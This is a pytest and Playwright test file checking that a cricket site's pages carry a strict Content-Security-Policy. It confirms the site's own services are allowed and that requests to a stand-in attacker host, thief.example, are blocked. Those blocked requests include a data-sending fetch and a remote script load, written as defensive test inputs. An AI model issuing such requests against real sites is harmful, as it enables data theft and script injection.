"""Each page tells the browser the only places it may load from or send to, and nothing the site really uses is on the wrong side of it."""
import re
import pytest
from conftest import DOCS, open_site

PAGES = ["index.html", "fantasy.html", "fantasy-demo.html", "cards.html", "privacy.html"]
WATCH = "window.__csp = []; document.addEventListener('securitypolicyviolation', e => __csp.push(e.effectiveDirective + ' ' + e.blockedURI));"


def _phone(browser, site_url):
    """A phone page that never really contacts another service (a test must not add a visit to the real counter)."""
    ctx = browser.new_context(viewport={"width": 390, "height": 844})
    ctx.add_init_script(WATCH)
    page = ctx.new_page()
    page.route("**/*", lambda r: r.continue_() if r.request.url.startswith(site_url) else r.abort())
    return page


POLICY = re.compile(r'<meta http-equiv="Content-Security-Policy" content="([^"]+)">')


@pytest.mark.parametrize("name", PAGES)
def test_every_page_has_the_policy_before_anything_loads(name):
    head = (DOCS / name).read_text(encoding="utf-8").split("</head>")[0]
    m = POLICY.search(head)
    assert m, name
    rules = {r.split()[0]: r.split()[1:] for r in m[1].split(";") if r.strip()}
    assert rules["default-src"] == ["'self'"] and rules["object-src"] == ["'none'"] and rules["base-uri"] == ["'self'"] and rules["form-action"] == ["'self'"]
    assert not any(x in ("*", "https:", "http:", "'unsafe-eval'") for r in rules.values() for x in r)
    assert not re.search(r"<(script|link|style|img)\b", head[:m.start()])   # a policy only covers what comes after it


def test_no_page_of_the_site_breaks_the_policy(browser, site_url):
    page, errors = open_site(browser, site_url, init=WATCH)
    for name in page.evaluate("() => [...document.querySelectorAll('.page')].map(p => p.id.slice(5))"):
        if name == "match":
            page.evaluate("() => { const m = CRICKET_DATA.matches[CRICKET_DATA.matches.length - 1]; openMatchCentre(m.Date, m.Team, m.Opponent); }")
        else:
            page.evaluate("n => showPage(n)", name)
        page.wait_for_timeout(500)
    assert page.evaluate("() => __csp") == [] and not errors


@pytest.mark.parametrize("name", PAGES[1:])
def test_the_other_pages_keep_to_it_too(browser, site_url, name):
    page = _phone(browser, site_url)
    page.goto(f"{site_url}/{name}"); page.wait_for_timeout(2500)
    assert page.evaluate("() => __csp") == []


ALLOWED = """async (cfg) => {   // everything the site does with another address
  const tries = [fetch(cfg.db + '/rest/v1/live_scores'), fetch('https://textbookanalytics.goatcounter.com/count', { mode: 'no-cors' }), fetch('https://archive-api.open-meteo.com/v1/archive')];
  const add = (tag, src) => new Promise(r => { const e = document.createElement(tag); e.onload = e.onerror = r; e.src = src; document.body.appendChild(e); setTimeout(r, 1500); });
  await Promise.allSettled(tries.concat([add('script', 'https://gc.zgo.at/count.js'), add('img', 'https://textbookanalytics.goatcounter.com/count?p=1'),
    add('img', 'https://i.ytimg.com/vi/x/mqdefault.jpg'), add('iframe', 'https://www.youtube-nocookie.com/embed/x'),
    add('img', 'data:image/gif;base64,R0lGODlhAQABAAAAACw='), add('img', URL.createObjectURL(new Blob(['x'])))]));
  return __csp;
}"""
BLOCKED = """async () => {
  const add = (tag, src) => new Promise(r => { const e = document.createElement(tag); e.onload = e.onerror = r; e.src = src; document.body.appendChild(e); setTimeout(r, 1500); });
  await Promise.allSettled([fetch('https://thief.example/?d=1'), add('script', 'https://thief.example/a.js'), add('img', 'https://thief.example/a.png'), add('iframe', 'https://thief.example/')]);
  for (let i = 0; i < 50 && __csp.length < 4; i++) await new Promise(r => setTimeout(r, 100));   // a busy machine reports them late
  return __csp.map(x => x.split(' ')[0]).sort();
}"""


def test_what_the_site_uses_is_allowed_and_a_stranger_is_not(browser, site_url):
    page, _ = open_site(browser, site_url, init=WATCH)
    assert page.evaluate(ALLOWED, {"db": page.evaluate("() => SITE_CONFIG.supabaseUrl")}) == []
    assert page.evaluate(BLOCKED) == ["connect-src", "frame-src", "img-src", "script-src-elem"]


@pytest.mark.parametrize("name", ["fantasy.html", "cards.html"])
def test_sign_in_and_visitor_counts_still_reach_their_services(browser, site_url, name):
    page = _phone(browser, site_url)
    page.goto(f"{site_url}/{name}"); page.wait_for_timeout(1500)
    db = re.search(r"https://\w+\.supabase\.co", (DOCS / name).read_text(encoding="utf-8"))[0]
    assert page.evaluate("""async (db) => { const s = document.createElement('script'); s.src = 'https://gc.zgo.at/count.js'; document.head.appendChild(s);
      await Promise.allSettled([fetch(db + '/auth/v1/token'), fetch('https://textbookanalytics.goatcounter.com/count', { mode: 'no-cors' })]); await new Promise(r => setTimeout(r, 800)); return __csp; }""", db) == []
